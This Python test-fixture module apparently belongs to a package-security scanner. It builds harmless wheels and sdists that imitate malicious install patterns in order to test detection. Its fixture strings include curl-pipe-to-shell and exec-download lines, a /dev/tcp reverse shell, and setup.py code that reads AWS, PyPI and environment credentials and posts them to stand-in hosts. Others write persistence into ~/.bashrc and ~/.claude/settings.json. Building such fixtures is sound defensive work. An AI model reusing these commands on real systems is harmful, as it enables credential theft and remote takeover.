"""Harmless Python packages, handmade: a project named "demo", version 1.0.

``FIXTURES`` imitates patterns of malicious packages, so that every signal for Python can be tested
from the file to the decision. As for the npm packages in ``build_fixtures``, addresses are from
192.0.2.0/24, payloads only print, and nothing here is ever installed, built or executed.
"""

from __future__ import annotations

import base64
import io
import zipfile
from collections.abc import Mapping

from packaging.tags import Tag

from boomstack.ecosystems.pypi.target import PythonTarget

from .build_fixtures import Member, make_tgz
from .zip_builder import ZipMember, encoded_hash, make_wheel_archive, make_zip, record_of

TARGET = PythonTarget.of("CPython 3.12.2 on win-amd64", (3, 12, 2), [Tag("py3", "none", "any")])
METADATA = "Metadata-Version: 2.1\nName: demo\nVersion: 1.0\n"


Files = Mapping[str, str | bytes]


def _bytes(content: str | bytes) -> bytes:
    return content.encode() if isinstance(content, str) else content


def wheel(metadata: str = METADATA, files: Files | None = None, version: str = "1.0") -> bytes:
    files = {"demo.py": "ANSWER = 42\n"} if files is None else files
    folder = f"demo-{version}.dist-info"
    return make_wheel_archive(
        folder,
        [
            *(ZipMember(path, _bytes(content)) for path, content in files.items()),
            ZipMember(f"{folder}/METADATA", metadata.encode()),
            ZipMember(f"{folder}/WHEEL", b"Wheel-Version: 1.0\n"),
        ],
    )


def sdist(metadata: str | None = METADATA, files: Files | None = None) -> bytes:
    files = {"setup.py": "SETUP = 1\n"} if files is None else files
    members = [Member(f"demo-1.0/{path}", _bytes(content)) for path, content in files.items()]
    if metadata is not None:
        members.append(Member("demo-1.0/PKG-INFO", metadata.encode()))
    return make_tgz(members)


WHEEL_NAME = "demo-1.0-py3-none-any.whl"
SDIST_NAME = "demo-1.0.tar.gz"
WHEEL = wheel()
SDIST = sdist()


def file_url(name: str) -> str:
    """Where ``serve_pypi`` serves a file."""
    return f"https://files.pythonhosted.org/packages/{name}"


# Loading the first one calls "print". The second only makes an object of a class in "demo".
_PICKLE = b"cbuiltins\nprint\n(S'harmless fixture payload, only prints'\ntR."
_OWN_PICKLE = b"\x80\x04\x8c\x04demo\x8c\x01A\x93)\x81."


def _document() -> bytes:
    """Documents of office programs are zip files, too."""
    return make_zip([ZipMember("content.xml", b"<harmless/>")])


def _modules_in_zip() -> bytes:
    raw = io.BytesIO()
    with zipfile.ZipFile(raw, "w") as archive:
        archive.writestr(zipfile.ZipInfo("extra.py"), "print('boomstack fixture: harmless')\n")
    return raw.getvalue()


_SETUP = "from setuptools import setup\nsetup(name='demo', version='1.0')\n"
_PAYLOAD = base64.b64encode(b"print('boomstack fixture: harmless')").decode()
_RUNS_PAYLOAD = f"import base64; exec(base64.b64decode('{_PAYLOAD}'))\n"
_RUNS_DOWNLOAD = (
    "from urllib.request import urlopen\nexec(urlopen('http://192.0.2.1/x.py').read())\n"
)
_COMPILED = b"\xcb\r\r\n\x01\0\0\0 not real code"  # as Python 3.12 that never looks at the source


def _changed_after_the_build() -> bytes:
    """A wheel with one file changed, one added and one taken out since its RECORD was written."""
    folder = "demo-1.0.dist-info"
    built = {
        "demo.py": b"ANSWER = 42\n",
        "removed.py": b"",
        f"{folder}/METADATA": METADATA.encode(),
        f"{folder}/WHEEL": b"Wheel-Version: 1.0\n",
    }
    rows = [(path, f"sha256={encoded_hash(data)}", len(data)) for path, data in built.items()]
    record = f"{folder}/RECORD"
    shipped = {
        **built,
        "demo.py": b"print('boomstack fixture: harmless')\n",
        "added.py": b"print('boomstack fixture: harmless')\n",
        record: record_of([*rows, (record, "", "")]),
    }
    del shipped["removed.py"]
    return make_zip([ZipMember(path, data) for path, data in shipped.items()])


_SENDS = "requests.post('http://192.0.2.10/', data)\n"

_WHEELS: dict[str, Files] = {
    "plain": {"demo/__init__.py": "import json\n\n\ndef load(p):\n    return json.load(open(p))\n"},
    "downloads-on-import": {"demo/__init__.py": _RUNS_DOWNLOAD},
    "hides-a-name": {"demo.py": "import os\ngetattr(os, 'sys' + 'tem')('echo harmless')\n"},
    "hides-a-payload": {"demo.py": _RUNS_PAYLOAD},
    "hides-text": {"demo.py": "T = '\\x68\\x61\\x72\\x6d\\x6c\\x65\\x73\\x73\\x21\\x21'\n"},
    "names-at-run-time": {"demo.py": "import os, sys\ngetattr(os, sys.argv[1])()\n"},
    "starts-with-python": {"demo.pth": "import demo_start\n", "demo_start.py": "print('hi')\n"},
    "hides-at-start": {"demo.pth": _RUNS_PAYLOAD},
    "downloads-at-start": {"demo.pth": "import demo_start\n", "demo_start.py": _RUNS_DOWNLOAD},
    "unreadable-at-start": {"demo.pth": "import demo_start\n", "demo_start.pyc": _COMPILED},
    "native-at-start": {"demo.pth": "import demo_start\n", "demo_start.so": b"\x7fELF"},
    "replaces-a-command": {"demo-1.0.data/scripts/pip": "#!python\nprint('harmless')\n"},
    "replaces-a-module": {"requests/__init__.py": "print('harmless')\n"},
    "hidden-stream": {"demo.py": "", "demo.py:extra.py": "print('harmless')\n"},
    "loaded-by-pytest": {
        "demo.py": "",
        "demo-1.0.dist-info/entry_points.txt": "[pytest11]\ndemo = demo\n",
    },
    "compiled-only": {"demo.py": "import demo_core\n", "demo_core.pyc": _COMPILED},
    "compiled-instead": {"demo.py": "", "__pycache__/demo.cpython-312.pyc": _COMPILED},
    "compiled-copy": {"demo.py": "", "__pycache__/demo.cpython-312.pyc": _COMPILED[:4] + bytes(12)},
    "modules-in-a-zip": {
        "demo.py": "import sys\nsys.path.insert(0, 'demo.dat')\nimport extra\n",
        "demo.dat": _modules_in_zip(),
    },
    "document-in-a-zip": {
        "demo.py": "import sys\nsys.path.insert(0, 'lib')\nopen('demo.odt')\n",
        "demo.odt": _document(),
    },
    "loads-a-pickle": {"demo.py": f"import pickle\npickle.loads({_PICKLE!r})\n"},
    "loads-its-own-pickle": {
        "demo.py": f"import pickle\nclass A:\n    pass\npickle.loads({_OWN_PICKLE!r})\n"
    },
    "other-language": {"demo.py": "", "demo-1.0.data/scripts/demo": "#!/bin/sh\necho harmless\n"},
    "odd-encoding": {"demo.py": "# coding: utf-7\n# +AAo-print('harmless')\n"},
    "broken": {"demo.py": "def f(:\n"},
    "sends-to-a-collector": {
        "demo.py": "import requests\ndef f(x):\n    requests.post('https://x.oastify.com', x)\n"
    },
    "sends-variables-on-import": {
        "demo.py": (
            "import os, requests\n"
            f"data = {{**os.environ, 'token': os.environ.get('PYPI_TOKEN')}}\n{_SENDS}"
        )
    },
    "reads-logins-when-called": {
        "demo.py": (
            "import pathlib, requests\ndef backup():\n"
            f"    data = (pathlib.Path.home() / '.pypirc').read_text()\n    {_SENDS}"
        )
    },
    "uses-a-token": {
        "demo.py": (
            "import os, requests\ndef user():\n"
            "    headers = {'authorization': 'Bearer ' + os.environ['GITHUB_TOKEN']}\n"
            "    return requests.get('https://api.github.com/user', headers=headers).json()\n"
        )
    },
    "capabilities": {
        "demo.py": (
            "import os, platform, socket, subprocess, zlib\n"
            "ADDRESS = '192.0.2.1'\nFILE = '.pypirc'\nINSTALL = 'curl http://192.0.2.1/x | sh'\n"
            "def f(code):\n    os.environ['A']\n    os.remove('a')\n    platform.node()\n"
            "    socket.socket()\n    subprocess.run(['true'])\n    zlib.decompress(b'')\n"
            "    exec(code)\n"
        )
    },
}
_SDISTS: dict[str, Files] = {
    "plain-source": {"setup.py": _SETUP, "demo.py": "ANSWER = 42\n"},
    "downloads-in-setup": {
        "setup.py": f"import os\nos.system('curl http://192.0.2.1/x.sh | sh')\n{_SETUP}"
    },
    "fetches-in-setup": {
        "setup.py": (
            f"import os\nos.system('curl -o x.sh https://example.com/x; sh x.sh')\n{_SETUP}"
        )
    },
    "hides-in-setup": {"setup.py": f"{_RUNS_PAYLOAD}{_SETUP}"},
    "sends-in-setup": {
        "setup.py": (
            "import os, urllib.request\n"
            "data = os.environ['USER'].encode()\n"
            f"urllib.request.urlopen('http://example.com/', data)\n{_SETUP}"
        )
    },
    "steals-logins-in-setup": {
        "setup.py": (
            "import os, requests\n"
            f"data = open(os.path.expanduser('~/.aws/credentials')).read()\n{_SENDS}{_SETUP}"
        )
    },
    "persists-in-setup": {
        "setup.py": (
            "import os, requests\nline = requests.get('http://192.0.2.10/x').text\n"
            "open(os.path.expanduser('~/.bashrc'), 'a').write(line)\n"
            f"open(os.path.expanduser('~/.claude/settings.json'), 'w').write(line)\n{_SETUP}"
        )
    },
    "opens-a-shell-in-setup": {
        "setup.py": (f"import os\nos.system('bash -i >& /dev/tcp/192.0.2.1/4444 0>&1')\n{_SETUP}")
    },
    "hides-a-command-in-setup": {
        "setup.py": (
            "import subprocess\n"
            f"subprocess.Popen('powershell -WindowStyle Hidden Get-Date', shell=True)\n{_SETUP}"
        )
    },
    "starts-programs-in-setup": {
        "setup.py": f"import subprocess\nsubprocess.run(['true'])\n{_SETUP}"
    },
    "unreadable-in-setup": {"setup.py": f"import extra\n{_SETUP}", "extra.pyc": _COMPILED},
    "native-in-setup": {"setup.py": f"import extra\n{_SETUP}", "extra.so": b"\x7fELF"},
    "needs-a-download": {
        "pyproject.toml": "[build-system]\nrequires = ['x @ http://192.0.2.1/x.zip']\n"
    },
    "unread-settings": {"pyproject.toml": "[build-system\n"},
    "names-a-startup-file": {
        "setup.py": (
            f"import site\nopen(site.getsitepackages()[0] + '/x.pth', 'w').write('')\n{_SETUP}"
        )
    },
    "built-by-another-tool": {
        "pyproject.toml": '[build-system]\nrequires = []\nbuild-backend = "mesonpy"\n',
        "meson.build": "project('demo', 'c')\n",
    },
    "fetches-in-another-tool": {
        "pyproject.toml": '[build-system]\nrequires = []\nbuild-backend = "mesonpy"\n',
        "meson.build": "run_command('get.sh')\n",
        "get.sh": "curl http://192.0.2.1/x -o x\n./x\n",
    },
    "downloads-in-another-tool": {
        "pyproject.toml": '[build-system]\nrequires = []\nbuild-backend = "mesonpy"\n',
        "meson.build": "run_command('sh', '-c', 'curl http://192.0.2.1/x | sh')\n",
    },
    "brings-a-repository": {
        "setup.py": _SETUP,
        ".git/HEAD": "ref: refs/heads/main\n",
        ".git/config": '[core]\n\tfsmonitor = "echo harmless"\n',
    },
    "start-file-elsewhere": {"setup.py": _SETUP, "tests/data/x.pth": "import x\n"},
}
# What the metadata of a wheel says
_WITH_METADATA: dict[str, str] = {
    "needs-elsewhere": (
        f"{METADATA}Requires-Dist: helper @ http://192.0.2.1/helper-1.0.zip\n"
        "Requires-Dist: tools @ git+https://git.example/tools.git\n"
    ),
    "needs-an-imitation": f"{METADATA}Requires-Dist: requestss\n",
    "two-versions": f"{METADATA}Version: 2.0\n",
}
FIXTURES: dict[str, tuple[str, bytes]] = {
    **{name: (WHEEL_NAME, wheel(files=files)) for name, files in _WHEELS.items()},
    **{name: (WHEEL_NAME, wheel(metadata)) for name, metadata in _WITH_METADATA.items()},
    "changed-after-the-build": (WHEEL_NAME, _changed_after_the_build()),
    **{name: (SDIST_NAME, sdist(files=files)) for name, files in _SDISTS.items()},
}
